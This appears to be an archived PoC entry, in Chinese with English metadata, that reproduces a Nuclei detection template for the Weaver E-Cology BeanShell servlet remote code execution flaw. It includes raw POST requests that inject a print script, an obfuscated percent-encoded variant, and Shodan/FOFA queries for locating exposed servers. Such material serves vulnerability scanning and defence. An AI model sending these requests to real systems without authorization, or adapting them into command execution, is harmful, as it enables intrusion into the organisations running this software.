---
title: 'weaver-ecology-bshservlet-rce: Weaver E-Cology BeanShell - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: weaver E-Cology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-bshservlet-rce.yaml
biupoc_url: https://poc.biu.life/ti/mdsWF4ikI3WvjrgiD0_n_hZbGnNVYpjb9WdhIJbrZsx31ccnzKH9VEdh-wRx4F2IZi13RtXv7y5J6mQgL5gMREhKUiZy7djum5DyDMSQ-rR62HCTtZrcZEauQKj3Nu8RLgMh
references:
- https://nsfocusglobal.com/weaver-e-cology-oa-system-remote-code-execution-vulnerability-threat-alert/
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=32132
- https://hivepro.com/threat-advisory/unauthenticated-rce-in-weaver-e-cology-actively-exploited/
- https://s4e.io/tools/weaver-e-cology-remote-code-execution
- https://securitybrief.co.uk/story/vega-spots-weaver-e-cology-attacks-within-days-of-patch
- https://cyberpress.org/weaver-e-cology-rce-flaw/
- https://thehackernews.com/2026/05/weaver-e-cology-rce-flaw-cve-2026-22679.html
- https://www.bleepingcomputer.com/news/security/weaver-e-cology-critical-bug-exploited-in-attacks-since-march/
- https://darkwebinformer.com/weaver-e-cology-rce-flaw-actively-exploited-via-exposed-debug-api/
- https://gbhackers.com/critical-weaver-e-cology-rce-exploit/
---

# weaver-ecology-bshservlet-rce: Weaver E-Cology BeanShell - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mdsWF4ikI3WvjrgiD0_n_hZbGnNVYpjb9WdhIJbrZsx31ccnzKH9VEdh-wRx4F2IZi13RtXv7y5J6mQgL5gMREhKUiZy7djum5DyDMSQ-rR62HCTtZrcZEauQKj3Nu8RLgMh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：weaver E-Cology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Weaver BeanShell contains a remote command execution vulnerability in the bsh.servlet.BshServlet program.

## PoC

```yaml
id: weaver-ecology-bshservlet-rce

info:
  name: Weaver E-Cology BeanShell - Remote Command Execution
  author: SleepingBag945
  severity: critical
  description: |
    Weaver BeanShell contains a remote command execution vulnerability in the bsh.servlet.BshServlet program.
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
    cwe-id: CWE-95
  metadata:
    verified: true
    max-request: 2
    vendor: weaver
    product: e-cology
    shodan-query: ecology_JSessionid
    fofa-query: app="泛微-协同办公OA"
  tags: beanshell,rce,weaver,vuln

http:
  - raw:
      - |
        POST /weaver/bsh.servlet.BshServlet HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        bsh.script=print%28%22{{randstr}}%22%29%3B
      - |
        POST /weaver/bsh.servlet.BshServlet HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        %62%73%68%2e%73%63%72%69%70%74=%70%72%69%6e%74%28%22{{randstr}}%22%29%3b

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "BeanShell Test Servlet"
          - "(?i)<pre>(\n.*){{randstr}}"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f1a2d556c9a5068fc8c40459028dfae0f69098c529448db0c0b2391306207139022100e7d5aff30efc7685e0864f55759b995d05a597f27639a3eaca499c53efccb95b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_weaver-ecology-bshservlet-rce-weaver-e-cology-beanshell-remote-command-execution.yaml`](../../pocs/2025/2025_weaver-ecology-bshservlet-rce-weaver-e-cology-beanshell-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/weaver-ecology-bshservlet-rce.yaml
- https://nsfocusglobal.com/weaver-e-cology-oa-system-remote-code-execution-vulnerability-threat-alert/
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=32132
- https://hivepro.com/threat-advisory/unauthenticated-rce-in-weaver-e-cology-actively-exploited/
- https://s4e.io/tools/weaver-e-cology-remote-code-execution
- https://securitybrief.co.uk/story/vega-spots-weaver-e-cology-attacks-within-days-of-patch
- https://cyberpress.org/weaver-e-cology-rce-flaw/
- https://thehackernews.com/2026/05/weaver-e-cology-rce-flaw-cve-2026-22679.html
- https://www.bleepingcomputer.com/news/security/weaver-e-cology-critical-bug-exploited-in-attacks-since-march/
- https://darkwebinformer.com/weaver-e-cology-rce-flaw-actively-exploited-via-exposed-debug-api/
- https://gbhackers.com/critical-weaver-e-cology-rce-exploit/
